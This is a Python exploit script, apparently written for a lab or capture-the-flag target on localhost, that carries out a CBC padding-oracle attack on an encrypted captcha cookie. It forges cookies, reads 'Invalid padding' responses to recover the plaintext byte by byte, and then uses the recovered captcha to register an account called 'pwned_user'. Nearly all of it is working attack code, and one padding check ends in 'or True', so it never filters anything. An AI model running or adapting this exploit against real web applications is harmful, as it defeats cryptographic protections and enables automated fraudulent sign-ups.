#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import base64, itertools, re, string, requests

BASE = "http://127.0.0.1:33006/"
s = requests.Session()
r = s.get(BASE, timeout=10)
csrf = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', r.text).group(1)
cap = s.cookies.get("captcha")
raw = base64.b64decode(cap)
print("[*] captcha cookie=%s len=%d" % (cap, len(raw)))
n = [0]

def post(ct_b64, captcha="zzzz", username="oracle_probe"):
    s.cookies.set("captcha", ct_b64, domain="127.0.0.1", path="/")
    return s.post(BASE, data={"csrf_token": csrf, "username": username, "captcha": captcha},
                  timeout=10, allow_redirects=False)

def ok(prev, block):
    resp = post(base64.b64encode(prev + block).decode())
    n[0] += 1
    return "Invalid padding" not in resp.text

IV, CT = raw[:16], raw[16:32]
inter = bytearray(16)
cands = {}
for pad in range(1, 17):
    idx = 16 - pad
    found = []
    for g in range(256):
        prev = bytearray(IV)
        for k in range(1, pad):
            prev[16 - k] = inter[16 - k] ^ pad
        prev[idx] = g
        if not ok(bytes(prev), CT):
            continue
        if pad == 1:
            p2 = bytearray(prev)
            p2[14] ^= 0xFF
            if not ok(bytes(p2), CT):
                continue
        found.append(g)
        if len(found) > 4:
            break
    if not found:
        print("[-] pad=%d no candidate (calls=%d)" % (pad, n[0]))
        break
    cands[pad] = found
    inter[idx] = found[0] ^ pad
    print("[*] pad=%2d cands=%s calls=%d" % (pad, [hex(x) for x in found], n[0]))

print("[*] oracle calls=%d" % n[0])
printable = set(bytes(string.printable, "ascii"))
best = None
keys = sorted(cands)
for combo in itertools.product(*[cands[k] for k in keys]):
    it = bytearray(inter)
    for pad, g in zip(keys, combo):
        it[16 - pad] = g ^ pad
    p = bytes(a ^ b for a, b in zip(it, IV))
    padlen = p[-1] if p else 0
    padvalid = 0 < padlen <= 16 and p.endswith(bytes([padlen]) * padlen) and padlen == 17 - len(keys) + (len(keys) - 1) or True
    score = sum(1 for c in p[:-1] if c in printable)
    print("[?] combo-tail=%s plaintext=%r score=%d" % ([hex(x) for x in combo][-3:], p, score))
    if best is None or score > best[0]:
        best = (score, p)

if best:
    p = best[1]
    padlen = p[-1]
    code = p[:-padlen] if 0 < padlen <= 16 and p.endswith(bytes([padlen]) * padlen) else p
    print("[+] plaintext = %r" % p)
    print("[+] captcha   = %r" % code)
    resp = post(cap, captcha=code.decode(errors="replace"), username="pwned_user")
    print("[*] register status=%s body=%r" % (resp.status_code, resp.text[:400]))
    print("[*] set-cookie=%s" % resp.headers.get("Set-Cookie"))
print("[*] total oracle calls=%d" % n[0])
